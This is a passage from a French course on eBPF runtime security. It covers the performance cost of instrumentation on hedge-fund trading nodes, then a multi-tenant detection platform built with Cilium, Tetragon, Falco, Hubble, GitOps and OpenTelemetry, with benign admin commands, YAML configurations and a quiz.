# Module 7 — Performance, faible latence et exploitation en production

## 7.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Modules 1 à 4 lus (hooks, maps, ring buffer, coût, Falco/Tetragon) ; lire `top`/`pidstat`, `perf`, percentiles, Kubernetes. Pas de TP ; prévoir une VM de test.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Surcoût eBPF** | CPU et latence ajoutés par le hook, le programme, le filtrage et le transport. | Pas « gratuit » : dépend de la fréquence et du chemin ; une moyenne faible cache une queue p99. |
| **Chemin critique** | Opérations entre un événement de marché et l'émission d'un ordre. | 1 % de CPU peut provoquer un jitter de plusieurs ms sur le bon cœur au mauvais moment. |
| **Ring buffer / pertes** | File noyau→utilisateur de taille fixe ; saturation = événements abandonnés. | Pertes souvent silencieuses : il faut compteurs et alerte. |
| **p50 / p99 / p99.9** | Percentiles de latence ; p99 : 1 % des requêtes dépasse la valeur. | La moyenne masque la queue qui touche les ordres (slippage). |
| **Jitter** | Variation de latence autour d'une médiane. | 200 µs est énorme pour un moteur, insignifiant pour un batch. |
| **CPU pinning / cpuset** | Restreindre un processus ou pod à des cœurs donnés. | Pinner le collecteur sur les cœurs du trading crée la contention ; voir hyperthreads et IRQ. |
| **IRQ affinity / housekeeping** | Cœurs réservés aux interruptions et tâches système. | Une IRQ réseau sur le cœur de la stratégie crée des pics invisibles en moyenne. |
| **Canari** | Sous-ensemble (nœud, namespace) recevant d'abord une version. | Sans critères de sortie ni rollback, ce n'est qu'un déploiement lent. |
| **SLO / budget d'erreur** | Objectif mesurable (latence, perte) et marge acceptable. | Sans fenêtre, mesure ni propriétaire, ce n'est pas un SLO. |

**Analogie.** Instrumenter un moteur de trading avec eBPF revient à **poser des capteurs sur un avion en vol** : légers, bien placés, sans saturer la boîte noire ni gêner la combustion. Un capteur bavard transforme l'observation en panne. On mesure la surchauffe avant d'ajouter le suivant.

**Enjeu hedge fund.** La latence se paie en slippage, la variance en risque opérationnel. Une politique qui ajoute 100 µs p99 sur les ordres peut coûter plus que l'incident évité ; une sonde qui perd 20 % des événements donne une fausse assurance. Il faut **chiffrer le compromis** : surcoût mesuré, pertes mesurées, portée limitée, preuve et rollback.

## 7.1 Où part le coût d'une instrumentation eBPF

```text
événement noyau
   -> hook (tracepoint/kprobe/LSM/cgroup/tc)   coût d'entrée + fréquence
   -> programme eBPF (filtre, map lookups)     complexité, instructions, verifier
   -> map/agrégation (per-CPU, LRU, hash)      mémoire, contention
   -> ring buffer / perf buffer                copies, réveil utilisateur, pertes
   -> agent (Falco/Tetragon/Cilium)            parsing, enrichissement, export
   -> SIEM / stockage                          réseau, ingestion, rétention
```

| Élément | Facteur de coût | Ordre de grandeur indicatif | À mesurer |
|---|---|---|---|
| Hook | fréquence de la fonction | `execve` rare vs `openat`/`read` très chaud | appels/s sur la charge réelle |
| Programme | instructions, branches, maps | microsecondes par événement, cumulées | cycles/événement, CPU de l'agent |
| Filtre | où il s'applique | filtrer dans le noyau réduit le transport, pas le hook | volume avant/après filtre |
| Ring buffer | taille, débit, nombre de consommateurs | saturation en rafale | drops, occupation, latence de vidage |
| L7 / chiffrement | proxy, inspection, crypto | latence et mémoire additionnelles | p50/p99, CPU/nœud, MTU |
| Enrichissement | lookup K8s, labels, DNS | pic quand l'API ou le cache est lent | latence d'export, backlog |

**Mesurer, pas supposer.** Comparez une charge de référence avec et sans instrumentation, sur le même noyau, la même charge, les mêmes réglages CPU. Utilisez un générateur de charge synthétique proche du profil de trading (rafales, faible latence, multicœur), puis `pidstat -w -u -t`, `perf stat`, `bpftrace` et vos métriques applicatives p50/p99/p99.9. Un écart de moyenne peut être faible alors que la queue p99 explose.

```bash
lscpu | grep -E 'CPU\(s\)|Thread|Core|NUMA|Model name'
pidstat -w -u -t -p "$(pgrep -f falco | head -1)" 1 10
bpftool prog show | head
```

**Lecture pas à pas** : `lscpu` donne le nombre de CPU logiques, les cœurs physiques, l'hyperthreading et les nœuds NUMA, indispensables pour choisir les cœurs à réserver. `pidstat -w -u -t` montre CPU et changements de contexte par thread ; une augmentation des commutations pendant la charge signale une contention avec les threads applicatifs. `bpftool prog show` inventorie les programmes chargés et leur type ; un excès de programmes sur un même hook ou un pic de `memlock` mérite investigation. Piège : mesurer sur une machine de bureau ou avec une charge inactive ne prédit pas le comportement d'un serveur de marché saturé.

> **Erreur de débutant**
> Activer toutes les politiques Tetragon, toutes les règles Falco et la visibilité L7 Hubble « pour voir », puis conclure que eBPF est lent. Le coût vient rarement d'eBPF seul : il vient du cumul de hooks chauds, de règles redondantes, d'un buffer saturé et d'un export qui bloque. Mesurez chaque couche séparément avant de blâmer le noyau.

## 7.2 Ring buffer, pertes d'événements et dimensionnement

Un ring buffer est une file circulaire partagée entre programmes noyau et agent utilisateur. Si le producteur écrit plus vite que le consommateur ne lit, des événements sont abandonnés. Le classeur n'est pas une garantie : les événements perdus ne sont pas rejoués.

**Dimensionnement de base** : débit = événements/s × taille moyenne d'événement. Si une sonde produit 20 000 événements/s de 250 octets, cela fait 5 Mo/s ; un buffer de 64 Mo offre environ 12 secondes de marge à débit constant. Mais une rafale x10 consomme la marge en ~1,2 s. Ajoutez le nombre de consommateurs, la latence de parsing/enrichissement et le temps de réveil de l'agent. Préférez **filtre noyau + agrégation** plutôt qu'un buffer géant : la mémoire eBPF est limitée et coûteuse.

| Symptôme | Cause probable | Vérification | Correction |
|---|---|---|---|
| Compteurs de drops > 0 | agent trop lent, buffer trop petit, rafale | métriques agent, logs de perte | filtrer au hook, augmenter buffer avec mesure, paralléliser/optimiser l'agent |
| CPU agent élevé, drops nuls | filtres trop larges, hooks trop chauds | `pidstat`, volume par règle | réduire la portée, échantillonner, supprimer doublons |
| Latence applicative en dents de scie | contention scheduler, IRQ, cache | p99, `perf`, IRQ affinity | isoler cœurs, déplacer agent/IRQ, réduire fréquence |
| Enrichissement K8s lent | API lente, cache inefficace | latence d'export, logs client API | cache local, files de secours, rate limiting |
| Mémoire noyau en hausse | maps non bornées, clés uniques | `bpftool map show`, métriques | maps LRU, agrégation, clés bornées |

**Preuve de perte** : ne vous contentez pas d'un dashboard « OK ». Injectez une rafale contrôlée, comparez le nombre d'événements émis par un compteur de référence et le nombre reçu côté agent, alors que l'agent est chargé. Documentez le taux de perte et la latence d'export. En production, alertez sur toute perte non nulle pour les sources de sécurité critiques (Lecture de jeton, exec, refus réseau) et acceptez un échantillonnage explicite pour les sources de volume.

## 7.3 CPU par cœur, pinning et isolation

La latence d'un moteur de trading dépend de la **stabilité** du cœur qui exécute le thread critique : interruptions réseau, ksoftirqd, migrations, hyperthreads voisins et agents de sécurité peuvent créer du jitter. eBPF s'exécute dans le contexte du processus ou du noyau au moment du hook : si le hook est sur un chemin chaud, il s'ajoute directement à ce thread. Les programmes de collecte et les agents, eux, tournent sur des cœurs choisis ; s'ils partagent un cœur avec la stratégie, la contention revient.

- **Séparer les rôles** : réservez des cœurs « housekeeping » pour le système, les IRQ, les agents de sécurité et la collecte ; isolez les cœurs applicatifs avec `isolcpus`/`nohz_full`/`rcu_nocbs` ou des cpusets, selon votre distribution et votre plateforme.
- **Pinner les agents** : placez le collecteur et les DaemonSets de sécurité sur une plage dédiée ; évitez `Guaranteed` sans contrôle du CPU ou du throttling sur les nœuds de trading.
- **IRQ et hyperthreads** : vérifiez où arrivent les IRQ des cartes réseau et si le SMT active des voisins de cœur. Un cœur logique « libre » peut partager un cœur physique avec la stratégie.
- **NUMA** : gardez l'agent et ses buffers près de la mémoire du nœud ; une migration NUMA ajoute des accès distants et des latences.
- **Priorité** : n'utilisez pas `SCHED_FIFO` pour un agent de collecte sur un cœur critique ; une boucle temps réel mal bornée peut affamer le moteur. Préférez l'isolation et des cœurs dédiés.

```bash
taskset -pc "$(pgrep -f tetragon | head -1)"
cat /proc/$(pgrep -f tetragon | head -1)/status | grep -E 'Cpus_allowed_list|Mems_allowed_list'
ps -eo pid,psr,pcpu,comm --sort=-pcpu | head
```

**Lecture pas à pas** : `taskset -pc` montre l'affinité actuelle ; vérifiez qu'elle ne chevauche pas les cœurs de votre charge de marché. `Cpus_allowed_list` et `Mems_allowed_list` confirment le cpuset et le nœud NUMA. `ps -eo ... psr` indique sur quel cœur tournent les processus les plus gourmands ; un croisement avec les cœurs isolés est un signal d'alerte. Piège : déplacer un agent est inefficace si ses IRQ ou ses threads de collecte restent sur les cœurs critiques ; vérifiez aussi le throttling cgroup et les quotas Kubernetes.

## 7.4 Tuning des hooks, des filtres et des règles

Le meilleur événement est celui qui n'est jamais produit. Tunez dans cet ordre : **supprimer** la règle inutile, **filtrer** dans le noyau, **agréger** avant transport, **exporter** seulement ce qui est nécessaire, puis **mesurer** le résidu.

| Mauvais réflexe | Meilleure approche | Pourquoi |
|---|---|---|
| Hook sur `sys_enter` universel | tracepoint stable ou hook ciblé, filtre par cgroup/pod | `sys_enter` est très fréquent et générique |
| Règle sur tous les namespaces | `podSelector`/namespace, labels, `matchBinaries` | réduit le bruit et la surface d'impact |
| Tout en L7 | L7 sur les API à haut risque seulement | le proxy coûte latence et mémoire |
| Plusieurs agents sur le même hook | arbitrer les sources, corréler sans dupliquer | coût et volume cumulés |
| Événements un par un vers le SIEM | agrégats, échantillonnage, batch | maîtrise du débit et du stockage |
| Buffer énorme pour « ne rien perdre » | buffer dimensionné + filtres + alerte de perte | la mémoire ne remplace pas la capacité de traitement |

Surveillez aussi la compatibilité noyau/CO-RE, le nombre de programmes par hook, `memlock`, les map lookups par événement et la fréquence de `bpf_trace_printk` (à proscrire en production). En cas de doute, mesurez l'impact d'une seule règle sur une charge synthétique avant de l'ajouter au ruleset.

## 7.5 Déploiement progressif, SLO et coût

Un rollout eBPF/sécurité se conduit comme un changement de production :

1. **Laboratoire** : validation fonctionnelle, tests positifs/négatifs, noyau et runtime cibles.
2. **Canari** : un nœud ou un namespace pilote, observation seule (`Post`, audit, Falco log seul), métriques de coût et de pertes.
3. **Élargissement** : plusieurs nœuds/namespaces, comparaison avec la ligne de base, revue des faux positifs.
4. **Enforcement** : seulement après critères de sortie ; activation par palier, politique réversible, plan de rollback testé.
5. **Optimisation** : suppression des règles redondantes, ajustement des filtres, revue mensuelle du budget CPU et du volume SIEM.

**Critères de sortie** : dérive p99 dans le seuil convenu avec les traders (par exemple 1 % ou quelques dizaines de µs), CPU agent sous budget, pertes nulles sur les sources critiques, faux positifs maîtrisés, rollback testé. **Monitoring** : CPU/mémoire par agent et nœud, événements/s, drops, buffer, latence d'export, retard de collecte, erreurs de chargement BPF, âge de la dernière politique, saturation SIEM.

```bash
helm history falco -n falco
kubectl -n falco rollout status ds/falco --timeout=120s
kubectl -n falco get pods -o wide
# Métriques (adaptez le service et le port à votre installation)
kubectl -n falco port-forward svc/falco-falcosidekick 2801:2801 &
curl -s localhost:2801/metrics | grep -Ei 'falco|event|drop' | head
```

**Lecture pas à pas** : `helm history` date les révisions et permet `helm rollback` ; `rollout status` confirme un redémarrage sans boucle ; `get pods -o wide` vérifie la couverture par nœud. `curl /metrics` donne événements et drops selon la configuration ; les noms de métriques varient selon le chart. Piège : un rollout « vert » ne dit rien du coût ; croisez-le avec `pidstat`, les percentiles applicatifs et les pertes.

**Capacité et coût** : estimez par nœud le CPU des agents (0,2 à 1 vCPU selon charge), la mémoire des buffers, le débit SIEM (événements/s × taille), le stockage chaud/froid et la rétention. À 1 Ko et 1 000 événements/s, comptez ~86 Go/jour brut. Arbitrez avec la valeur de détection : une règle à 50 alertes/jour pour 0 vrai positif coûte plus qu'elle ne protège. **Conformité** DORA/NIS2 : maîtrise des changements, journalisation, preuve de surveillance, incidents, tiers. Documentez rétention (validée par la conformité), UTC/NTP, accès, intégrité et tests de restauration.

> **En production / hedge fund**
> Définissez un budget de performance par charge : par exemple « sur les nœuds de trading, le surcoût p99 de l'instrumentation reste sous X µs et les pertes sont nulles sur les sources critiques ». Faites-le signer par la plateforme, la sécurité et le trading. Toute règle qui dépasse le budget passe en revue ou est désactivée. Un tableau de bord unique montre coût, pertes, couverture et SLO ; il est revu en comité de risque.

> **À savoir expliquer**
> Pourquoi le coût d'eBPF dépend du hook et de la fréquence plus que du langage ; comment un ring buffer plein provoque des pertes silencieuses ; pourquoi la moyenne de latence est trompeuse ; et pourquoi pinning, IRQ et hyperthreads comptent autant que le nombre de cœurs.

## 7.6 Quiz

1. Pourquoi un programme eBPF sur `openat` coûte-t-il beaucoup plus qu'un programme sur `execve`, même avec un code identique ?
2. Un dashboard affiche un CPU agent à 2 % et pourtant des événements manquent. Quelles causes et quels indicateurs vérifiez-vous ?
3. Pourquoi la moyenne de latence ne suffit-elle pas pour un moteur de trading, et quels percentiles et réglages système regardez-vous ?
4. Décrivez trois leviers pour réduire le coût d'une détection sans perdre la couverture, et leurs limites.
5. Quels critères de sortie et quelles métriques conditionnent le passage d'un canari à l'enforcement en production ?

<details><summary>Réponses</summary>

1. Le coût dépend d'abord de la fréquence : `openat` est appelé des milliers à millions de fois par seconde, `execve` beaucoup moins. Chaque appel paie l'entrée du hook, le filtre et les accès aux maps ; le transport s'ajoute si l'événement passe. On mesure en appels/s × cycles par appel.
2. Un CPU bas peut cacher un buffer saturé, un agent bloqué sur l'export, une rafale, un throttle cgroup ou une perte noyau silencieuse. Vérifiez drops Falco/Tetragon/Hubble, occupation buffer, latence d'export, backlog, throttles cgroup, charge de l'API/cache K8s et événements/s avant/après filtre. Un CPU moyen bas n'exclut pas une queue p99 élevée.
3. La moyenne masque la queue : quelques requêtes lentes sont noyées dans beaucoup de requêtes rapides. Regardez p99/p99.9 et le jitter sur le chemin des ordres ; côté système, CPU, IRQ affinity, hyperthreads, migrations, NUMA, throttles et réseau. Comparez avec et sans instrumentation sur la même charge.
4. Filtrer dans le noyau et supprimer les règles inutiles réduit le transport, pas le coût du hook ; agréger/échantillonner ou limiter L7 réduit le débit mais crée des angles morts à documenter ; déplacer agent et IRQ sur des cœurs housekeeping et supprimer les doublons réduit la contention mais exige un plan capacité et un contrôle des hyperthreads. Chaque levier est validé par tests positif/négatif et mesure p99.
5. Critères : p99/p99.9 dans le budget convenu avec le trading, CPU/mémoire agents sous budget, pertes nulles sur les sources critiques, faux positifs maîtrisés, tests positifs/négatifs/non-régression réussis, rollback testé. Métriques : latence et jitter, CPU par nœud, événements/s, drops, buffer, latence d'export, erreurs de chargement, SLO et coût SIEM.

</details>

# Module 8 — Projet : plateforme de détection et réponse

## 8.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Modules 1 à 7 maîtrisés : modèles eBPF, Falco, Tetragon, Cilium/Hubble, corrélation, preuve et budget de performance. Le projet final s'appuie sur les six TP déjà réalisés ; aucun TP supplémentaire n'est demandé. Prévoir un dépôt Git, un cluster kind ou un lab jetable, un stockage d'artefacts et, si possible, un collecteur OpenTelemetry et un SIEM local.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Multi-tenant** | Plusieurs équipes, entités ou stratégies partagent la plateforme avec isolation logique des identités, réseaux, données et politiques. | Un namespace n'est pas une frontière de sécurité complète ; les nœuds et les agents voient l'hôte entier. |
| **Plan de contrôle sécurité** | Ensemble versionné des politiques, règles, configurations et exceptions qui pilote les capteurs. | Un `kubectl apply` manuel hors dépôt crée une dérive invisible et non auditée. |
| **GitOps** | Le dépôt Git est la source de vérité ; un contrôleur réconcilie l'état du cluster avec les commits approuvés. | Un `sync` automatique sans tests ni approbation peut propager une erreur à tous les tenants. |
| **Policy as code** | Politiques Cilium, `TracingPolicy`, règles Falco, RBAC et admission exprimées comme du code testé et revu. | Une politique syntaxiquement valide peut être fonctionnellement dangereuse (sélecteur trop large). |
| **Normalisation** | Mise au format commun des événements (horodatage UTC, identité, pod, tenant, source, sévérité) avant corrélation. | Corréler sur l'IP seule ou sur un nom de pod recyclé crée des faux rapprochements. |
| **Corrélation** | Rapprochement de plusieurs signaux dans une fenêtre temporelle pour produire une alerte de plus haute confiance. | Deux capteurs qui voient la même action ne sont pas deux faits indépendants. |
| **SIEM / lac de données** | Stockage et moteur de détection central des journaux de sécurité, avec rétention et accès contrôlés. | Le SIEM n'est pas une sauvegarde : sans plan de restauration, une corruption efface la preuve. |
| **OpenTelemetry** | Standard et SDK/collecteur pour collecter, transformer et exporter métriques, traces et logs. | Les logs runtime ne sont pas des traces applicatives : ne confondez pas schéma et sémantique. |
| **SLO / budget d'erreur** | Objectif mesurable de disponibilité ou de latence, et marge d'échec acceptée sur une fenêtre. | Un SLO sans mesure de la perte d'événements donne une fausse assurance. |
| **RPO / RTO** | Perte de données maximale admissible et durée maximale de reprise après sinistre. | Un RPO de 5 minutes exige une réplication testée, pas seulement une sauvegarde nocturne. |
| **Preuve d'audit** | Artefact horodaté UTC, sourcé, hashé et à accès restreint démontrant qu'un contrôle a fonctionné. | Une capture d'écran sans date, sans source ni hash n'est pas une preuve défendable. |

**Analogie.** Une plateforme multi-tenant avec Cilium, Hubble, Tetragon et Falco ressemble à un **aéroport avec plusieurs terminaux** : chaque compagnie a ses portes, ses badges et ses bagages, mais les caméras, le contrôle d'accès et les secours sont partagés. Les politiques par code sont le règlement de l'aéroport ; le SIEM est la salle de supervision ; les preuves d'audit sont les enregistrements réglementaires. Un terminal mal isolé contamine tous les vols, et une caméra éteinte ne doit jamais être signalée comme « verte ».

**Enjeu hedge fund.** La plateforme doit détecter une compromission de moteur de marché ou de clé courtier en minutes, sans ajouter de jitter aux ordres, sans mélanger les données de deux fonds ou stratégies, et en produisant un dossier opposable à la direction des risques et au régulateur. Chaque choix d'architecture se justifie par un **risque couvert**, un **coût chiffré**, un **propriétaire** et une **preuve rejouable**.

## 8.1 Architecture multi-tenant : Cilium, Tetragon, Falco, Hubble, SIEM et OpenTelemetry

```text
  +------------------------- Plan de contrôle GitOps -------------------------+
  |  depot politiques (Cilium, Tetragon, Falco, RBAC, OTel, exceptions)      |
  |  CI: lint + tests politiques + signatures + approbation               |
  |  CD: reconciliation par tenant, vagues de deploiement, rollback       |
  +------------------------------------+------------------------------------+
                                       | applique / surveille
  +------------------------------------v------------------------------------+
  | Cluster Kubernetes partage (tenants A et B)                           |
  |  - Cilium: datapath, identites, politiques L3/L4/L7, quotas           |
  |  - Hubble: flux, verdicts, DNS, preuve reseau                          |
  |  - Tetragon: exec/fichier/reseau, Post puis enforcement cible          |
  |  - Falco: regles comportementales, exceptions etroites                 |
  |  - RBAC + admission: empeche les workloads et politiques interdits     |
  |  - OTel Collector DaemonSet: collecte locale, file, redaction          |
  +----+----------------------+----------------------+---------------------+
       | node-local           | node-local           | node-local
       v                      v                      v
  +---------+            +---------+            +---------+
  | Tenant A|            | Tenant B|            | Systeme |
  | flux    |            | flux    |            | agents  |
  +----+----+            +----+----+            +----+----+
       \                      |                      /
        +---------------------+---------------------+
                              v
              +-------------------------------+
              | Passerelle OTel (par zone)    |
              | auth, tenant_id, taux, buffer |
              +---------------+---------------+
                              v
        +---------------------+----------------------+
        |  SIEM / lac evenements  |  Metriques Prometheus |
        |  correlation, alertes   |  SLO, drops, cout     |
        |  cas, preuves, rétention |  tableaux de bord     |
        +--------------------------------------------+
                              |
                              v
        +--------------------------------------------+
        | Reponse: runbooks, quarantaine, break-glass|
        | journal de decision UTC, dossier d'audit   |
        +--------------------------------------------+
```

| Composant | Responsabilité | Portée | Mode de défaillance principal |
|---|---|---|---|
| **Cilium** | Connectivité, identités, politiques L3/L4/L7/DNS, chiffrement, isolation des tenants. | Cluster, par nœud, par endpoint. | Politique trop large ou `kubeProxyReplacement` mal configuré coupe le trafic légitime. |
| **Hubble** | Verdicts, flux, DNS, L7, métriques réseau et preuves de refus. | Agent par nœud, relay cluster, UI/API. | Relay indisponible ou rétention courte : preuve réseau perdue ou incomplète. |
| **Tetragon** | Traçage précis des processus, fichiers, capacités et actions noyau. | Cluster ou namespace selon la politique. | Sélecteur trop large, `Sigkill` involontaire, événements perdus en rafale. |
| **Falco** | Règles comportementales, macros/listes, alertes et intégration SIEM. | DaemonSet par nœud, règles cluster. | Sonde non active, exception trop large, ring buffer saturé. |
| **OTel Collector** | Réception, enrichissement, redaction, batch, file d'attente, export. | DaemonSet local + passerelle. | Saturation mémoire, disque de file plein, perte silencieuse à l'export. |
| **SIEM / lac** | Corrélation, détection, cas, rétention chaude/froide, preuves. | Central, multi-tenant. | Coût ingérable, requêtes lentes, mauvaise séparation des accès tenants. |
| **GitOps** | Source de vérité, revue, traçabilité, réconciliation et rollback. | Dépôt et contrôleur. | Dérive manuelle, secret en clair, synchronisation d'une politique non testée. |

**Isolation multi-tenant.** Les workloads de deux fonds ou de deux stratégies ne partagent ni ServiceAccount, ni namespace de production, ni clé de chiffrement, ni routes réseau par défaut. Les labels `tenant` sont posés à l'admission et propagés dans les événements ; les politiques Cilium et les règles d'accès au SIEM s'appuient sur ces labels, pas sur une convention de nommage fragile. Les agents restent des composants de confiance partagés : un attaquant qui obtient `CAP_SYS_ADMIN` ou un accès au nœud peut observer l'hôte, d'où l'importance de séparer les nœuds sensibles et de protéger les DaemonSets.

```yaml
apiVersion: v1
kind: Namespace
metadata:
  name: trading-a
  labels:
    tenant: fonds-a
    tier: trading
    pod-security.kubernetes.io/enforce: restricted
---
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: deny-cross-tenant
  namespace: trading-a
spec:
  endpointSelector: {}
  ingress:
    - fromEndpoints:
        - matchLabels:
            tenant: fonds-a
  egress:
    - toEndpoints:
        - matchLabels:
            tenant: fonds-a
    - toEntities:
        - kube-apiserver
        - cluster
```

- `pod-security.kubernetes.io/enforce: restricted` bloque les pods privilégiés ; ce n'est pas suffisant seul, mais c'est une barrière d'admission peu coûteuse.
- Le `CiliumNetworkPolicy` n'autorise, par défaut, que les flux intra-tenant explicitement sélectionnés, l'API Kubernetes et les services de cluster nécessaires. Adaptez les règles DNS et sorties métier ; testez toujours un flux légitime avant l'enforcement.
- La portée réelle dépend du sélecteur : `endpointSelector: {}` cible tous les endpoints du namespace ; une politique cluster-wide `CiliumClusterwideNetworkPolicy` doit être réservée aux règles transverses revues et limitées.

**Lecture pas à pas.** `kubectl get ns --show-labels` vérifie que chaque tenant porte un label opposable. `kubectl get cnp -A` montre la couverture ; grep sur les noms ne prouve rien, lisez les sélecteurs. `hubble observe --namespace trading-a --last 50` montre les flux autorisés et refusés. `cilium status` confirme le datapath, Hubble et l'encryption. `kubectl get tracingpolicy` et `kubectl -n falco logs ds/falco -c falco` confirment que les capteurs sont chargés et qu'aucune erreur de règle n'est remontée. Piège : un pod `Running` et un DaemonSet `1/1` ne garantissent ni la détection, ni l'absence de pertes.

> **En production / hedge fund**
> Définissez une matrice de tenancy explicite : entités, données autorisées, réseaux autorisés, équipe d'exploitation, rétention et accès au SIEM. Un tenant « trading » peut être sur des nœuds dédiés ou des pools isolés ; un tenant « recherche » ne doit pas voir les jetons de production. Testez l'isolation avec un test positif (le flux intra-tenant passe) et un test négatif (le flux inter-tenant est refusé et Hubble le prouve). Ne partagez jamais une clé de chiffrement de journaux entre deux entités réglementées.

> **Erreur de débutant**
> Croire qu'un namespace par équipe suffit à faire du multi-tenant. Sans RBAC étroit, admission, policies réseau, filtrage des données dans le pipeline et séparation des accès au SIEM, un tenant peut lire les événements de l'autre ou lancer un pod privilégié qui observe l'hôte.

## 8.2 Politiques as code et GitOps

Le dépôt contient tout ce qui peut modifier la sécurité ou la visibilité : politiques Cilium, `TracingPolicy`, règles Falco, exceptions, RBAC, quotas, configuration OTel et tableaux de bord. Les secrets n'y sont jamais en clair ; ils sont référencés par un gestionnaire de secrets et une identité de workload.

```text
plateforme-runtime/
  clusters/
    prod/
      kustomization.yaml
      tenants/trading-a/
      tenants/research-b/
  policies/
    cilium/base/ tenant-isolation.yaml allow-dns.yaml
    tetragon/base/ exec-observe.yaml enforcement/
    falco/rules/ exceptions/ values.yaml
  observability/
    otel/collector.yaml
    dashboards/ slo.yaml
  tests/
    positif/ negatif/ scenarios/
  runbooks/
  evidence/
```

| Étape du pipeline | Contrôle | Preuve attendue |
|---|---|---|
| Revue de code | Deux relecteurs dont un sécurité ; propriétaire par chemin. | Pull request approuvée, discussion et commit liés. |
| Validation statique | `kubectl apply --dry-run=server`, `helm template`, lint YAML, schémas JSON, politique interdite en CI. | Sortie CI verte attachée à la PR. |
| Tests de politiques | Cluster éphémère : test positif, test négatif, non-régression des règles modifiées. | Rapport de test et événements horodatés UTC. |
| Admission | Refus des pods privilégiés, `hostPath`, capacités dangereuses, images non approuvées. | Événement de refus et règle d'admission versionnée. |
| Déploiement | Synchronisation par vagues : lab, canari, pilote, général ; approbation manuelle pour l'enforcement. | Historique GitOps, diff, identité de l'opérateur, heure UTC. |
| Observation | Dérive, échecs de réconciliation, volume et faux positifs. | Tableau de bord et alerte de dérive. |

```yaml
apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: policies-prod
  namespace: argocd
spec:
  project: security-platform
  source:
    repoURL: https://git.example.internal/platform/runtime-policies.git
    targetRevision: main
    path: clusters/prod
  destination:
    server: https://kubernetes.default.svc
    namespace: security-system
  syncPolicy:
    automated:
      prune: true
      selfHeal: true
    syncOptions:
      - CreateNamespace=true
      - ApplyOutOfSyncOnly=true
```

- `targetRevision` doit être un commit épinglé ou une branche protégée, jamais une branche personnelle.
- `selfHeal` corrige une modification manuelle, mais ne remplace pas l'alerte de dérive : une correction silencieuse peut masquer une intrusion ou un incident.
- Les politiques d'enforcement Tetragon, les règles Falco bloquantes et les politiques réseau de refus passent par une approbation explicite et un mode observation préalable.

**Tests et exceptions.** Chaque règle arrive avec au moins un test positif (elle doit déclencher), un test négatif (un cas légitime ne doit pas déclencher) et un test de non-régression si elle remplace une règle existante. Les exceptions sont des fichiers versionnés avec un propriétaire, une justification, une date d'expiration, un périmètre étroit (binaire, image, namespace, parent) et une revue périodique. Une exception sans date d'expiration est un angle mort permanent.

```bash
# Verification locale avant revue (outils selon votre depot)
kubectl apply --dry-run=server -f policies/cilium/base/tenant-isolation.yaml
helm template falco falcosecurity/falco -n falco -f policies/falco/values.yaml >/tmp/falco-rendu.yaml
kubectl apply --dry-run=server -f policies/tetragon/base/exec-observe.yaml
kubectl diff -f clusters/prod/tenants/trading-a/ || true
```

**Lecture pas à pas.** Le dry-run serveur vérifie le schéma et l'admission sans appliquer ; il ne prouve pas le comportement réseau. `helm template` rend les manifests pour relire les valeurs effectives avant déploiement. `kubectl diff` montre ce qui changerait dans le cluster ; une différence inattendue révèle une dérive ou un manifeste incomplet. En CI, utilisez un cluster éphémère pour exécuter les tests positifs et négatifs, puis détruisez-le : un test uniquement statique ne détecte pas un sélecteur qui matche tout.

> **Erreur de débutant**
> Mettre les politiques dans le dépôt mais continuer à appliquer des correctifs urgents en `kubectl apply` direct. Le dépôt devient une documentation obsolète, la dérive n'est pas auditable et le prochain `selfHeal` annule silencieusement le correctif. Tout changement d'urgence passe par une procédure break-glass journalisée, puis est régularisé dans Git.

## 8.3 Pipeline de collecte, normalisation et corrélation d'alertes

Le pipeline reçoit des événements hétérogènes (JSON Falco, JSON Tetragon, flux Hubble, audit Kubernetes, métriques) et doit produire des alertes **dédupliquées, enrichies, attribuées à un tenant et horodatées UTC**. La règle d'or : l'événement brut est conservé dans le lac, l'alerte est une vue dérivée et rejouable.

```text
Falco ---> sidecar/agent ---+
Tetragon -> export-stdout --+--> OTel Collector (noeud) --+
Hubble --> export/flux -----+    - file/otlp receivers    |
Audit K8s -> webhook/OTel --+    - redaction, batch       |
Metriques -> Prometheus ----+    - file locale + memlim   |
                                        |                  |
                                        v                  v
                                Passerelle OTel (zone) --> SIEM (correlation)
                                        |                     |
                                        +--> Object store <---+
                                             (preuves brutes,
                                              archive, rejeu)
```

**Normalisation minimale.** Chaque événement normalisé porte : `time` UTC ISO 8601, `tenant`, `cluster`, `namespace`, `pod_uid`, `container`, `node`, `process` ou `exec_id`, `source` (falco, tetragon, hubble, audit), `severity`, `rule_id`, `raw_ref`. L'IP et le nom de pod sont des attributs secondaires : ils se recyclent. Les identités de processus et le pod UID sont les clés de jointure stables.

```yaml
receivers:
  filelog:
    include:
      - /var/log/pods/security-*/*/*.log
    start_at: end
    operators:
      - type: json_parser
        parse_from: body
      - type: move
        from: attributes.time
        to: timestamp
  otlp:
    protocols:
      grpc:
        endpoint: 0.0.0.0:4317
processors:
  memory_limiter:
    check_interval: 5s
    limit_mib: 512
    spike_limit_mib: 128
  resource:
    attributes:
      - key: tenant
        from_attribute: k8s.namespace.labels.tenant
        action: upsert
  attributes:
    actions:
      - key: process.args
        action: delete
      - key: k8s.secret
        action: delete
  batch:
    send_batch_size: 2000
    timeout: 5s
exporters:
  otlphttp:
    endpoint: https://collector-gw.security-system.svc:4318
  file:
    path: /var/lib/otel/queue/falco.jsonl
service:
  pipelines:
    logs:
      receivers: [filelog, otlp]
      processors: [memory_limiter, resource, attributes, batch]
      exporters: [otlphttp, file]
```

- `memory_limiter` protège le nœud ; un collecteur qui mange la mémoire d'un nœud de trading provoque plus de dégâts que l'événement manqué.
- La suppression d'attributs sensibles (`process.args`, secrets, jetons) doit être revue : certains arguments sont nécessaires à l'investigation. Préférez une redaction ciblée à une suppression globale, et documentez ce qui n'est jamais collecté.
- L'export `file` local est une **file de secours**, pas une sauvegarde définitive : surveillance de l'espace disque et rotation obligatoires.
- Les champs exacts varient selon les versions de Falco, Tetragon et Hubble ; normalisez dans une couche dédiée et testez les schémas à chaque montée de version.

| Corrélation | Signaux | Fenêtre | Décision |
|---|---|---|---|
| **Shell suspect + sortie** | Falco shell dans conteneur, Tetragon `execve`, Hubble flux sortant. | 2 min | Alerte haute : vérifier parent, utilisateur, destination, image. |
